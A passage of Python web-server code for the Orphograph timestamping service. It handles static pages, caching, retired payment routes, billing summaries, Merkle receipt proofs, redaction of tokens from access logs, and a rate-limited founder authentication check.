_RETIRED_BTC_PREFIXES = ("/buy/", "/api/btc-order/", "/pay/btc/")


def _is_retired_btc_path(path: str) -> bool:
    """True if this path belonged to the withdrawn direct-BTC order rail.

    Normalised the same way _is_private_path normalises, so a dotted or
    doubled-slash spelling of a retired path cannot slip past the guard and
    land on the static handler — /pay/./btc.html resolves to the same document.

    posixpath.normpath STRIPS a trailing slash, so "/buy/" arrives here as
    "/buy" and "/pay/btc/" as "/pay/btc". That is why there are no slashed
    entries in the exact set: they would be unreachable. It also means "/buy/"
    with no id normalises onto the card page and correctly does NOT retire.
    """
    p = posixpath.normpath("/" + path.lstrip("/"))
    if p in _RETIRED_BTC_EXACT:
        return True
    return any(p.startswith(pre) for pre in _RETIRED_BTC_PREFIXES)


# Static pages that are served but must stay out of search. Founder decision
# 2026-09-28: /lp/start is a paid-traffic landing page nothing links to, so it
# keeps working and asks not to be indexed. The page carries a robots meta tag
# too; the header is for crawlers that read headers only, and for HEAD, which
# has no page to read. Keyed on the file the request resolves to, not on the
# URL, so every spelling that serves the page (/lp/start, /lp/start/) carries
# it. Lower-case, because a case-insensitive disk (a Mac dev box) serves
# /LP/Start from the same file.
_NOINDEX_STATIC_FILES = frozenset({"lp/start.html"})


def _send_robots_header(handler: BaseHTTPRequestHandler, target: Path) -> None:
    if target.relative_to(WEB_DIR).as_posix().lower() in _NOINDEX_STATIC_FILES:
        handler.send_header("X-Robots-Tag", "noindex")


# ─── the retired Lightning (L402) rail ──────────────────────────────────────
#
# Founder decision 2026-09-28: retired until someone asks for it. Unlike the
# direct-BTC rail above, the code is fenced, not deleted: the switch is
# lightning.LIGHTNING_RETIRED, and while it is True POST /api/ln/quote and any
# anchor request carrying an L402 credential answer 410 with this body. One
# message for both, so a caller reads the same thing wherever it meets the
# rail. ASCII only, as the BTC message above explains for status lines.
_LIGHTNING_RETIRED = {
    "error": "Lightning payments are retired.",
    "detail": "Pay-per-anchor over Lightning (L402) has been withdrawn.",
    "hint": "Pay by card checkout: Packs and the Standing Order at "
            "https://orphograph.com/pricing",
}
# The anchor form adds what happened to THIS request. A caller who sent an
# L402 credential beside a pack token or an x402 payment must be told that
# neither was used, or it cannot know whether to resend.
_LIGHTNING_RETIRED_ANCHOR = {
    **_LIGHTNING_RETIRED,
    "detail": "Pay-per-anchor over Lightning (L402) has been withdrawn. This "
              "request was not anchored and nothing was charged: a pack token "
              "or an x402 payment sent with it was not used. Resend it without "
              "the Authorization: L402 header.",
    "charged": False,
}


def _serve_static(handler: BaseHTTPRequestHandler, rel_path: str) -> None:
    if rel_path in ("", "/"):
        rel_path = "index.html"
    rel_path = rel_path.lstrip("/")
    # Checked BEFORE the redirect and sibling-resolution logic below, so the
    # extensionless form cannot slip past by re-entering through another route.
    if _is_private_path(rel_path):
        handler.send_error(404, "not found")
        return
    target = (WEB_DIR / rel_path).resolve()
    if WEB_DIR not in target.parents and target != WEB_DIR:
        handler.send_error(403, "forbidden")
        return
    # Pages live at clean URLs: a direct GET of /<page>.html permanently
    # redirects to the extensionless form (query string preserved, so old
    # Stripe success URLs like /buy.html?stripe_session=… keep working).
    # Assets never end in .html. /index.html is left alone because the
    # root path is rewritten to it above and cannot be distinguished here.
    # The clean form re-resolves to the same file via the sibling logic
    # below (verified: no <name>.html coexists with <name>/index.html).
    # Gate on the RAW REQUEST path, not rel_path: internal callers (the
    # blog router, dir-index resolution) pass .html rel_paths for clean
    # request URLs — redirecting those loops the clean URL onto itself.
    from urllib.parse import urlparse as _urlparse
    _req_path = _urlparse(getattr(handler, "path", "")).path
    if _req_path.endswith(".html") and rel_path.endswith(".html") and rel_path != "index.html" and target.is_file():
        clean_rel = rel_path[: -len(".html")]
        if clean_rel.endswith("/index"):
            clean_rel = clean_rel[: -len("index")]
        from urllib.parse import urlparse
        query = urlparse(getattr(handler, "path", "")).query
        handler.send_response(301)
        handler.send_header("Location", "/" + clean_rel + (("?" + query) if query else ""))
        handler.send_header("Content-Length", "0")
        _security_headers(handler)
        handler.end_headers()
        return
    # Directory-style paths (e.g. /verify/) → resolve to <dir>/index.html.
    # But a directory with NO index.html that has a sibling <dir>.html
    # (e.g. web/mcp/ alongside web/mcp.html, web/press-kit/ alongside
    # web/press-kit.html) would otherwise 404 the clean URL /mcp. Prefer the
    # .html page in that case; the directory's own files stay reachable at
    # /<dir>/<file>.
    if target.is_dir():
        idx = target / "index.html"
        sibling = target.with_suffix(".html")
        target = idx if idx.is_file() else (sibling if sibling.is_file() else idx)
    # Clean URLs: an extensionless path (/faq, /method/architecture) serves the
    # matching <path>.html. The .html form keeps working too (backward-compatible
    # bookmarks/links); this only triggers when the bare path is not itself a
    # file or dir and a .html sibling exists.
    if target.suffix == "" and not target.exists():
        html_sibling = target.with_suffix(".html")
        if html_sibling.is_file():
            target = html_sibling
    if not target.exists() or not target.is_file():
        handler.send_error(404, "not found")
        return
    # The MIT LICENSE file ships extensionless (web/LICENSE, web/verify/LICENSE)
    # and is linked from footers sitewide + the verifier page; allow it through
    # the suffix allowlist and serve it as plain text below.
    if target.suffix not in ALLOWED_STATIC_SUFFIXES and target.name != "LICENSE":
        handler.send_error(403, "type not allowed")
        return

    # ETag from file mtime + size — weak validator, sufficient for our static set.
    try:
        stat = target.stat()
    except OSError:
        handler.send_error(500, "stat failed")
        return
    etag = _weak_etag(mtime=stat.st_mtime, size=stat.st_size)

    # If-None-Match short-circuit → 304 Not Modified (no body, no Content-Length>0).
    if_none = handler.headers.get("If-None-Match", "")
    if if_none and etag in if_none:
        handler.send_response(304)
        handler.send_header("ETag", etag)
        handler.send_header("Cache-Control", _static_cache_control(target.suffix, rel_path))
        _send_robots_header(handler, target)
        _security_headers(handler)
        handler.end_headers()
        return

    ctype, _ = mimetypes.guess_type(target.name)
    if not ctype and target.name == "LICENSE":
        ctype = "text/plain; charset=utf-8"
    ctype = ctype or "application/octet-stream"
    data = target.read_bytes()
    data, enc = _maybe_compress(handler, data, ctype)

    handler.send_response(200)
    handler.send_header("Content-Type", ctype)
    handler.send_header("Content-Length", str(len(data)))
    handler.send_header("Cache-Control", _static_cache_control(target.suffix, rel_path))
    handler.send_header("ETag", etag)
    if enc:
        handler.send_header("Content-Encoding", enc)
        handler.send_header("Vary", "Accept-Encoding")
    _send_robots_header(handler, target)
    _security_headers(handler)
    handler.end_headers()
    handler.wfile.write(data)


def _static_cache_control(suffix: str, rel_path: str = "") -> str:
    """Aggressive caching for binary assets, short caching for HTML.

    HTML can change with each deploy; let browsers revalidate fast.
    Binaries (svg, ico, ots, tar.gz) effectively immutable per filename.

    Brand assets — seal*.png, lockup.png, favicon*, apple-touch-icon-*.png,
    og-image.png — are served with a 30-day immutable cache. These filenames
    are cache-busted via ?v=N query strings, so the response is safe to pin.
    Blog HTML was ALSO pinned 30-day immutable on the premise that "an
    existing slug never changes its content" — but every post in web/blog/
    has been edited since publication, and `immutable` blocks revalidation
    even on an explicit reload. A published correction was therefore
    invisible to anyone who had loaded the page, for up to 30 days, with no
    cache-bust available (HTML carries no ?v=). Blog HTML now takes the same
    short-lived treatment as every other HTML page.
    """
    name = rel_path.rsplit("/", 1)[-1].lower()
    is_brand_asset = (
        (name.startswith("seal") and name.endswith(".png"))
        or name == "lockup.png"
        or name.startswith("favicon")
        or (name.startswith("apple-touch-icon-") and name.endswith(".png"))
        or name == "og-image.png"
    )
    if is_brand_asset:
        # Versioned filenames only — safe to pin because the URL changes
        # when the bytes do.
        return "public, max-age=2592000, immutable"
    short_lived = {".html", ".json", ".webmanifest"}
    if suffix in short_lived:
        return "public, max-age=300, must-revalidate"
    if rel_path.startswith("sample/"):
        # _serve_static already lstrips the leading slash; POSIX-only server.
        # The sample bundle's bytes CHANGE at fixed URLs when the canonical
        # receipt's proofs upgrade (pending → Bitcoin-attested). A day-stale
        # /sample/a.ots beside a 5-minute /sample/index.json is the drift
        # this bundle exists to disprove.
        return "public, max-age=300, must-revalidate"
    return "public, max-age=86400"


def _stripe_has_no_such_subscription(result: dict) -> bool:
    """Stripe's answer for a subscription it has no record of: HTTP 404 with
    code resource_missing. Both are required. A 404 alone can come from a
    wrong base URL or a proxy, and resource_missing can name some other
    object; either way the subscription may still be billing."""
    return result.get("status") == 404 and result.get("stripe_code") == "resource_missing"


def _period_end_day(row: dict) -> str | None:
    try:
        return datetime.fromtimestamp(
            float(row.get("current_period_end")), timezone.utc).date().isoformat()
    except (TypeError, ValueError, OverflowError, OSError):
        return None


def _billing_summary(outcomes: list[dict]) -> dict:
    """What account deletion did to the billing, in words and as a field,
    from the outcome of each subscription."""
    stopped = [o for o in outcomes if o["outcome"] == "cancel_at_period_end"]
    if not outcomes:
        return {"outcome": "no_subscription", "subscriptions": outcomes,
                "detail": "No subscription was on file, so there is nothing to bill."}
    if not stopped:
        return {"outcome": "already_ended", "subscriptions": outcomes,
                "detail": ("Your subscription had already ended, so it will not renew."
                           if len(outcomes) == 1 else
                           "Your subscriptions had already ended, so none will renew.")}
    days = sorted(o["period_end"] for o in stopped if o.get("period_end"))
    last = days[-1] if days else None
    if len(stopped) == 1:
        words = ("Your subscription will not renew. It is set to cancel at the end "
                 "of the current billing period" + (f", on {last}" if last else ""))
    else:
        words = (f"Your {len(stopped)} subscriptions will not renew. Each is set to "
                 "cancel at the end of its current billing period"
                 + (f", the last on {last}" if last else ""))
    return {"outcome": "cancel_at_period_end", "period_end": last, "subscriptions": outcomes,
            "detail": words + ". No refund was issued for the current period."}


_SHA256_HEX_RE = re.compile(r"[0-9a-fA-F]{64}")
_VERIFY_OUTPUT_SCOPE = ("Compares the supplied SHA-256 with the receipt hash or a "
                        "recorded folder entry. This does not verify Bitcoin confirmation, "
                        "time of existence, authorship, or accuracy.")


def _receipt_preview_copy(record: dict) -> str:
    if not record.get("found") or record.get("private"):
        return "No record with this id."
    return "Orphograph receipt record. Check the timestamp proof separately."


def _read_receipt_manifest(rid: str) -> dict:
    """The stored folder manifest of receipt `rid`, read only from inside the
    receipts directory. Every route that reaches here has already matched
    RECEIPT_ID_RE, so no id can name another path; this re-checks it where
    the path is built (defense in depth, and the form code scanning can see):
    the id must match fully, and the resolved file must sit under the
    receipts directory. Raises ValueError otherwise, OSError/JSONDecodeError
    on a missing or unreadable file."""
    if not RECEIPT_ID_RE.fullmatch(rid):
        raise ValueError("invalid receipt id")
    base = os.path.realpath(engine.RECEIPTS_DIR)
    target = os.path.realpath(os.path.join(base, rid, "manifest.json"))
    if not target.startswith(base + os.sep):
        raise ValueError("manifest path escapes the receipts directory")
    with open(target, encoding="utf-8") as fh:
        return json.load(fh)


def _folder_inclusion_proof(manifest: dict, rel_path: str, *,
                            leaf_index: int | None = None,
                            tree: merkle.MerkleTree | None = None) -> dict:
    """One proof implementation shared by inclusion_proof and verify_output.

    Path-only lookup retains the first occurrence of a path. The output
    lookup instead binds the exact matched leaf index, including repeated
    path strings, and may pass the tree it has just rebuilt. The manifest
    must reconstruct its own root before a proof is returned.
    """
    if tree is None:
        tree = merkle.MerkleTree.from_manifest(manifest)
    if leaf_index is None:
        proof = tree.inclusion_proof(rel_path)
        file_hex = next(leaf.get("file_sha256_hex") for leaf in manifest["leaves"]
                        if leaf.get("path") == rel_path)
    else:
        # A path-only proof resolves the first occurrence. Use the index
        # of this already-validated leaf for the output route. The tree's
        # levels have already been reconstructed and checked against its
        # anchored root; fold siblings along that exact index, using the
        # same promotion rule as MerkleTree.inclusion_proof.
        leaves = manifest["leaves"]
        if type(leaf_index) is not int or not 0 <= leaf_index < len(leaves):
            raise ValueError("leaf index outside tree")
        leaf = leaves[leaf_index]
        if leaf["path"] != rel_path:
            raise ValueError("leaf index does not match path")
        idx = leaf_index
        proof = []
        for level in tree._levels[:-1]:
            if idx == len(level) - 1 and len(level) % 2 == 1:
                idx //= 2
                continue
            if idx % 2 == 0:
                proof.append(("R", level[idx + 1].hex()))
            else:
                proof.append(("L", level[idx - 1].hex()))
            idx //= 2
        file_hex = bytes.fromhex(leaf["file_sha256_hex"]).hex()
    return {
        "root_hex": manifest.get("root_hex"),
        "path": rel_path,
        "file_sha256_hex": file_hex,
        "merkle_algorithm": manifest.get("algorithm"),
        "proof": proof,
    }

def _anchor_response_body(record: dict, *, distinct: dict, low_redundancy: bool,
                          pack_consumed: bool, pack_remaining: int,
                          credit_refunded: bool, notify_ignored: bool,
                          subscription_active: bool,
                          x402_fields: dict | None) -> dict:
    """The 200 body of POST /api/anchor: one builder for a first anchor and
    for an x402 replay that answers with the receipt a payment already
    bought, so the two shapes cannot drift."""
    site = os.environ.get("SITE_URL", "https://orphograph.com").rstrip("/")
    rid = record["receipt_id"]
    return {
        "receipt_id": rid,
        "created_at": record["created_at"],
        "hash_hex": record["hash_hex"],
        "sha512_hex": record.get("sha512_hex"),
        "client_label": record.get("client_label"),
        "calendars_ok": record["calendars_ok"],
        "calendars_total": record["calendars_total"],
        # Five servers reach four calendars: both counts are reported so
        # neither number has to carry a meaning it does not have.
        **distinct,
        "low_redundancy": low_redundancy,
        "pack_consumed": pack_consumed,
        "pack_remaining": pack_remaining,
        "credit_refunded": credit_refunded,
        **({"notify_email_ignored": "email_needs_lowercase"} if notify_ignored else {}),
        "subscription_active": subscription_active,
        "successes": [{"calendar": s["calendar"], "ots_path": s["ots_path"]}
                      for s in record.get("successes") or []],
        "failures": record.get("failures") or [],
        # Provenance fields echo only when the sanitizer accepted them —
        # a client that sent a proof needs to SEE whether it survived
        # (the capture daemon's sidecar writer relies on this echo).
        **({"zk_provenance": record["zk_provenance"]}
           if record.get("zk_provenance") else {}),
        **({"hardware_attestation": record["hardware_attestation"]}
           if record.get("hardware_attestation") else {}),
        # Distribution-friendly URLs. Every API caller (a workflow tool,
        # an SDK user, a curl script) gets the receipt's public URL and
        # an embeddable badge URL without having to read docs and
        # hand-construct them. Receipt UI uses these too.
        "receipt_url": f"{site}/r/{rid}",
        "badge_url": f"{site}/api/badge/{rid}.svg",
        "verify_url": f"{site}/api/receipt/{rid}",
        **(x402_fields or {}),
    }


class Handler(BaseHTTPRequestHandler):
    server_version = "orphograph/0.1"
    timeout = REQUEST_TIMEOUT_SEC  # close slow / dead connections so a thread isn't pinned

    # send_error() previously rendered the stdlib "Error response" template —
    # unbranded, no stylesheet, no path back into the site. A visitor who
    # mistypes a URL (e.g. /lp/agent-receipt for /lp/agent-receipts) should
    # land on a page that looks like Orphograph and links onward. External
    # stylesheets only (CSP is style-src 'self'; inline styles are dropped).
    # The stdlib substitutes %(code)d / %(message)s and HTML-escapes the
    # message, so dynamic error text cannot inject markup here.
    error_content_type = "text/html;charset=utf-8"
    error_message_format = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>%(code)d — Orphograph</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex">
<link rel="icon" type="image/png" href="/favicon.png?v=8">
<link rel="stylesheet" href="/style.css?v=8">
<link rel="stylesheet" href="/blog.css?v=1">
<link rel="stylesheet" href="/css/orpho-tokens.css?v=2">
<link rel="stylesheet" href="/css/orpho-primitives.css?v=3">
<link rel="stylesheet" href="/index.css?v=22">
</head>
<body class="orpho">
<header>
  <div class="brand"><a href="/">orphograph</a></div>
  <nav>
    <a href="/learn">how it works</a>
    <a href="/#tiers">pricing</a>
    <a href="/lp/">guides</a>
    <a href="/about">about</a>
  </nav>
</header>
<main class="blog-post">
  <article class="post-header">
    <h1>%(code)d — %(message)s</h1>
    <p class="post-meta muted">The address may have been mistyped, or the page may have moved.</p>
  </article>
  <section class="post-body">
    <ul>
      <li><a href="/">Home</a> — anchor a file, inspect the tiers</li>
      <li><a href="/lp/">Guides</a> — including agent action receipts</li>
      <li><a href="/learn">How anchoring works</a></li>
    </ul>
  </section>
</main>
<footer>
  <small><a href="/">← Home</a> · <a href="/lp/">Guides</a> · The office does not transmit your file</small>
</footer>
</body>
</html>
"""

    # The access log is REBUILT from the request, never pattern-matched over
    # the raw line. Four review rounds of #261 each found a URL shape the
    # pattern rules missed (`//a/`, `/A/`, `%61`, `/./`, `/../`, a nested
    # `?e=`, `;`, a vertical tab, `?token=` that no rule named) while the
    # server itself acted on the value, so a live sign-in token, claim code,
    # address, invite code or checkout-session id reached the log. Now:
    #   * the request line is split exactly as the stdlib splits it;
    #   * a path is kept only if it is plain characters and, resolved with
    #     posixpath.normpath and case-folded, names no bearer route; a bearer
    #     route keeps its name (`/a/[redacted]`) and nothing else survives;
    #   * a query value is kept only for a listed key AND a plain value;
    #   * an error message keeps only the text before `(`, where the stdlib
    #     echoes the raw request line;
    #   * control characters AND the backslash are escaped, as the stdlib does.
    # `q` and `label` are not listed (a private vault search on
    # /api/me/anchors), nor coupon/promo codes (spendable). `ref` is: a
    # referral code is made to be shared in links. But until 2026-09-27 a
    # referral code was ref_ + 12 characters of the bearer claim code, and those
    # links are still in claim emails, so a `ref` value carrying a run of 12+
    # token characters goes (see _LOG_REF_TOKEN_RUN). NOT `pack`: the legacy
    # `/?pack=pk_…` link (web/app.js, web/assets/pack.js) carries the claim
    # code itself.
    _LOG_KEEP_PARAMS = frozenset({
        "v", "plan", "variant", "ref", "status", "size", "receipt_id",
        "limit", "before", "stripe", "print", "nolenis", "private", "probe",
        "next",
    })
    # Parameter NAMES the log may show (their values still go): the kept keys
    # plus the ones whose values are redacted by design.
    _LOG_KNOWN_KEYS = _LOG_KEEP_PARAMS | frozenset({
        "e", "email", "code", "token", "id", "stripe_session", "session_id",
        "pack", "q", "label", "coupon", "promo", "prefilled_promo_code",
        "path", "order", "from", "to", "subject",
    })
    _LOG_TOKEN_LIKE = re.compile(r"[A-Za-z0-9_-]{16,}")
    _LOG_REF_TOKEN_RUN = re.compile(r"[A-Za-z0-9_-]{12,}")
    _LOG_PLAIN_PATH = re.compile(r"/[A-Za-z0-9/_.,~-]*")
    _LOG_PLAIN_VALUE = re.compile(r"[A-Za-z0-9_.,:-]{0,128}")
    _LOG_PLAIN_MESSAGE = re.compile(r"[A-Za-z0-9 ,.'_-]{0,200}")
    _LOG_BEARER_ROUTES = ("/a/", "/api/pack/balance/")
    # Routes whose next segment is an identifier: a receipt id (which opens a
    # private receipt), an order id (which reads its payment state). The log
    # names the route template, not the identifier (@log-route-template).
    # /blog/ slugs are public and stay readable.
    _LOG_ID_ROUTES = ("/r/", "/api/receipt/", "/api/verify/", "/api/verify_folder/",
                      "/api/verify_output/", "/api/badge/", "/certificate/",
                      "/api/nowpayments/order/", "/api/me/receipt/",
                      "/api/xrpl/invoice/")
    _LOG_CONTROL_TABLE = {
        **{c: f"\\x{c:02x}" for c in (*range(0x20), *range(0x7f, 0xa0))},
        ord("\\"): "\\\\",
    }

    @staticmethod
    def _log_fold(path: str) -> str:
        """`path` resolved the way a client or proxy might: slashes
        collapsed, dot segments applied, case folded; with a trailing /."""
        return posixpath.normpath("/" + path.lower().lstrip("/")) + "/"

    @classmethod
    def _log_bearer_route(cls, path: str) -> str | None:
        """The bearer route `path` resolves to (the folded path STARTS with
        it), or None. `/blog/a/x` is not `/a/` (@log-bearer-startswith)."""
        folded = cls._log_fold(path)
        for route in cls._LOG_BEARER_ROUTES:
            if folded.startswith(route):
                return route
        return None

    @classmethod
    def _log_mentions_bearer(cls, path: str) -> bool:
        """A bearer route appears anywhere in the folded path. Not a route,
        but a token pasted after it is still a live credential."""
        folded = cls._log_fold(path)
        return any(route in folded for route in cls._LOG_BEARER_ROUTES)

    @classmethod
    def _log_path(cls, path: str) -> str:
        if not cls._LOG_PLAIN_PATH.fullmatch(path):
            return "[redacted-path]"
        route = cls._log_bearer_route(path)
        if route is not None:
            return route + "[redacted]"
        folded = cls._log_fold(path)
        # Folded like the bearer rule, so /R/<id> and //r/<id> are templated
        # too; checked before the mention rule, so /r/<id>/a/ keeps no id.
        for route in cls._LOG_ID_ROUTES:
            if folded.startswith(route) and len(folded) > len(route):
                return route + "{id}"
        if cls._log_mentions_bearer(path):
            # `/blog/a/x` is an ordinary path; `/x/a/<token>` still holds one.
            tails = [folded.split(r, 1)[1] for r in cls._LOG_BEARER_ROUTES if r in folded]
            if any(cls._LOG_TOKEN_LIKE.search(t) for t in tails):
                return "[redacted-path]"
        return path

    @classmethod
    def _log_query(cls, query: str) -> str:
        parts = []
        for part in query.split("&"):
            if "=" not in part:
                parts.append(part if part == "" else "[redacted]")
                continue
            raw_key, raw_value = part.split("=", 1)
            key = unquote_plus(raw_key).strip().lower()
            value = unquote_plus(raw_value)
            if key == "next":
                keep = (bool(cls._LOG_PLAIN_PATH.fullmatch(value))
                        and not cls._log_mentions_bearer(value))
            else:
                keep = key in cls._LOG_KEEP_PARAMS and bool(cls._LOG_PLAIN_VALUE.fullmatch(value))
                if keep and key == "ref":
                    tail = value[4:] if value.lower().startswith("ref_") else value
                    keep = not cls._LOG_REF_TOKEN_RUN.search(tail)
            # The KEY is request data too (`/?pk_<code>=1`): it is shown only
            # when it names a parameter this server knows.
            shown_key = raw_key if key in cls._LOG_KNOWN_KEYS else "[redacted]"
            if keep and key == "next":
                # The same template rule as the path: no receipt or order id.
                parts.append(f"{raw_key}={cls._log_path(value)}")
                continue
            parts.append(part if keep else f"{shown_key}=[redacted]")
        return "&".join(parts)

    @classmethod
    def _log_target(cls, target: str) -> str:
        path, sep, query = target.partition("?")
        if "://" in path:  # absolute form: keep the scheme and host, judge the path
            scheme, _, rest = path.partition("://")
            host, slash, tail = rest.partition("/")
            if not re.fullmatch(r"[A-Za-z][A-Za-z0-9+.-]*", scheme) or not re.fullmatch(r"[A-Za-z0-9.:-]*", host):
                return "[redacted-target]"
            path = f"{scheme}://{host}" + cls._log_path(slash + tail) if slash else f"{scheme}://{host}"
        else:
            path = cls._log_path(path)
        return path + (sep + cls._log_query(query) if sep else "")

    def _log_requestline(self) -> str:
        words = str(getattr(self, "requestline", "") or "").split()
        if len(words) == 3:
            method, target, version = words
            if re.fullmatch(r"[A-Z]{1,16}", method) and re.fullmatch(r"HTTP/\d(\.\d)?", version):
                return f"{method} {self._log_target(target)} {version}"
        elif len(words) == 2 and re.fullmatch(r"[A-Z]{1,16}", words[0]):
            return f"{words[0]} {self._log_target(words[1])}"
        return "[unparsed request line]"

    def parse_request(self):  # noqa: N802 (stdlib name)
        # Start the clock once the request line is read, not in
        # handle_one_request, which also spans the idle keep-alive wait.
        self._t_request = time.monotonic()
        return super().parse_request()

    def log_request(self, code="-", size="-"):
        code = getattr(code, "value", code)
        self.log_message('"%s" %s %s', self._log_requestline(), str(code), str(size))
        # @stats-cold-start: the access log carried no duration, so a route
        # that timed out at the edge after each deploy could not be placed.
        # log_request runs when the response starts, after the handler's work.
        started = getattr(self, "_t_request", None)
        if started is not None:
            took = time.monotonic() - started
            if took >= SLOW_REQUEST_SEC:
                self.log_message('slow "%s" %.3fs', self._log_requestline(), took)

    def log_error(self, format, *args):  # noqa: A002 (stdlib signature)
        # Every stdlib and app error message is "code %d, message %s"; the
        # message is where the stdlib echoes the raw line ("Bad request
        # syntax ('GET /a/<token>')"). Keep the words before `(`, if plain.
        if format == "code %d, message %s" and len(args) == 2:
            message = str(args[1]).split("(", 1)[0].strip()
            # Plain words only, and no token-shaped run: a message is the
            # claim-code / sign-in-token alphabet too.
            if (not self._LOG_PLAIN_MESSAGE.fullmatch(message)
                    or self._LOG_TOKEN_LIKE.search(message)):
                message = "[redacted]"
            self.log_message("code %d, message %s", args[0], message)
            return
        # Anything else (the stdlib's "Request timed out: %r") keeps its own
        # words and the TYPE of each argument, never the value.
        words = format.replace("%r", "%s").replace("%d", "%s")
        try:
            text = words % tuple(f"<{type(a).__name__}>" for a in args)
        except (TypeError, ValueError):
            text = "[error message redacted]"
        self.log_message("%s", text if self._LOG_PLAIN_MESSAGE.fullmatch(
            text.replace("<", "").replace(">", "").replace(":", "")) else "[error message redacted]")

    def log_message(self, fmt, *args):
        truncated = truncate_ip(self.client_address[0] if self.client_address else "")
        line = (fmt % args).translate(self._LOG_CONTROL_TABLE)
        sys.stderr.write(f"[{self.log_date_time_string()}] {truncated} - {line}\n")

    # BaseHTTPRequestHandler.send_error() never calls _security_headers(), so every
    # error answer — unknown paths, GET on POST-only API routes, a malformed login
    # token; 35 call sites — reached clients without HSTS, CSP, nosniff,
    # X-Frame-Options or Referrer-Policy. Found 2026-09-12 by a production sweep of
    # every dispatched route. send_error() flags the response and end_headers()
    # adds the bundle exactly once; responses that already call _security_headers()
    # never set the flag, so nothing is sent twice. The HEAD shim in do_HEAD wraps
    # the bound end_headers, so HEAD errors get the same headers.
    def send_error(self, code, message=None, explain=None):
        self._error_needs_security_headers = True
        try:
            super().send_error(code, message, explain)
        finally:
            self._error_needs_security_headers = False

    def end_headers(self):
        if getattr(self, "_error_needs_security_headers", False):
            self._error_needs_security_headers = False
            _security_headers(self)
        super().end_headers()

    def handle_one_request(self):  # noqa: N802 (stdlib name)
        # Clients (browsers, health probes, proxies) routinely disconnect before a
        # response finishes sending. The stdlib then propagates the write failure as
        # an unhandled BrokenPipeError/ConnectionResetError and dumps a full traceback
        # to stderr per occurrence — benign (the peer is gone, nothing more can be
        # sent) but it flooded the error log (~9k tracebacks / 19MB). Swallow only
        # those two connection-teardown errors, end the keep-alive loop, move on.
        # Any other exception still propagates so real bugs stay visible.
        try:
            super().handle_one_request()
        except (BrokenPipeError, ConnectionResetError):
            self.close_connection = True

    def _client_key(self) -> str:
        peer = self.client_address[0] if self.client_address else ""
        chosen = _resolve_peer_ip(
            self.headers.get(REAL_IP_HEADER, ""),
            self.headers.get("X-Forwarded-For", ""),
            peer,
            TRUST_PROXY_HEADERS,
        )
        return truncate_ip(chosen)

    def _lookup_allowed(self, limiter: TokenBucket, key: str) -> tuple[bool, float]:
        """Spend one token for a read-only lookup: (allowed, retry_seconds).

        do_HEAD runs the GET routing, so a HEAD used to spend from the bucket
        of the GET it mirrors. Link scanners and uptime probes send HEAD, and
        one on the buyer's network used up the budget the buyer's
        confirmation page polls with. That is now enforced once, for every
        limiter, by the mechanism: do_HEAD runs inside
        request_mode.safe_method() and TokenBucket spends a HEAD from a key
        of its own. This wrapper adds nothing on top; it stays so the two
        lookup routes read the same as before.
        """
        return limiter.check(key)

    def _record_demand(self, event: str, *, auth_path: str, surface: str,
                       outcome: str, api_key: str = "",
                       authenticated: bool = False, paid: bool = False) -> None:
        """Best-effort server-side demand event with no receipt mutation.

        Classification uses only server-verified auth facts. A caller cannot
        label itself human or office through a request field/header, and an
        analytics failure never changes the customer-facing operation.
        """
        try:
            origin = analytics.classify_origin(
                api_key=api_key if authenticated else "",
                authenticated=authenticated,
                paid=paid,
            )
            analytics.record_demand(
                event,
                origin_class=origin,
                auth_path=auth_path,
                surface=surface,
                outcome=outcome,
                client_key=self._client_key(),
            )
        except Exception as exc:  # noqa: BLE001 - telemetry must never break product
            sys.stderr.write(f"[demand] instrumentation unavailable: {type(exc).__name__}\n")

    def _analytics_ip(self) -> tuple[str, str]:
        """(/24-or-/48 truncated visitor IP, source label) for funnel rows.

        Separate from `_client_key` on purpose: that one buckets rate limits
        and must prefer the least-forgeable value; this one measures distinct
        visitors and must prefer the most accurate one. See
        `_resolve_analytics_ip`. Truncation is identical (`truncate_ip`), so
        the privacy posture is unchanged — a /24 for IPv4, /48 for IPv6, never
        a full address.
        """
        peer = self.client_address[0] if self.client_address else ""
        chosen, source = _resolve_analytics_ip(
            self.headers.get(CDN_CLIENT_IP_HEADER, ""),
            self.headers.get("X-Forwarded-For", ""),
            peer,
            TRUST_PROXY_HEADERS,
        )
        return truncate_ip(chosen), source

    def _founder_authorized(self) -> bool:
        """Shared gate for every /api/founder/* endpoint.

        Semantics (unchanged from the per-endpoint copies this replaces):
        constant-time compare of the X-Orpho-Founder header against the
        ORPHO_FOUNDER_TOKEN env var; unset token means the endpoints do not
        exist. Callers answer 404 on False so a probe cannot distinguish
        "wrong token" from "no such endpoint".

        New (2026-07-18): failures-only brute-force lockout. A failed compare
        consumes one token from _founder_fail_limiter (keyed by truncated
        client IP); once the bucket is empty the gate refuses WITHOUT
        comparing — so guessing is bounded at FOUNDER_FAIL_CAPACITY tries
        per refill window. A correct token never consumes, so the founder's
        own use is never throttled (unless an attacker on the founder's own
        /24 has just exhausted the bucket, which self-heals on refill).
        """
        token = os.environ.get("ORPHO_FOUNDER_TOKEN", "").strip()
        if not token:
            return False
        key = f"founder-fail:{self._client_key()}"
        if _founder_fail_limiter.peek(key) < 1.0:
            return False  # locked out — do not even run the compare
        if _founder_fail_global_limiter.peek(_FOUNDER_GLOBAL_FAIL_KEY) < 1.0:
            return False  # global lockout — distributed spray in progress
        supplied = self.headers.get("X-Orpho-Founder", "").strip()
        # Constant-time compare to avoid timing-side-channel leaks of the token.
        # As bytes: http.server decodes header bytes as latin-1, so a byte
        # 0x80-0xFF arrives as a non-ASCII char, and compare_digest refuses
        # non-ASCII str with a TypeError. That escaped the handler (dropped
        # connection, traceback) on every founder route and never reached the
        # failure budget below, so it told a prober which routes are real.
        # latin-1 gives back the bytes the client sent.
        import hmac as _hmac
        if _hmac.compare_digest(supplied.encode("latin-1", "replace"),
                                token.encode("utf-8")):
            return True
        _founder_fail_limiter.check(key)  # count the failed guess (per-IP)
        _founder_fail_global_limiter.check(_FOUNDER_GLOBAL_FAIL_KEY)  # and globally
        # Log lockout ENGAGEMENT transitions server-side only (stderr → fly
        # logs). Emitted exactly when the failed guess that emptied a bucket
        # lands; subsequent locked-out probes short-circuit above and stay
        # silent, so a spray cannot flood the log. Truncated IP only — the
        # same privacy posture as every other rate-limit key.
        if _founder_fail_limiter.peek(key) < 1.0:
            sys.stderr.write(
                f"[founder-auth] per-IP lockout engaged ip_trunc={self._client_key()} "
                f"after {FOUNDER_FAIL_CAPACITY} failed token guesses\n")
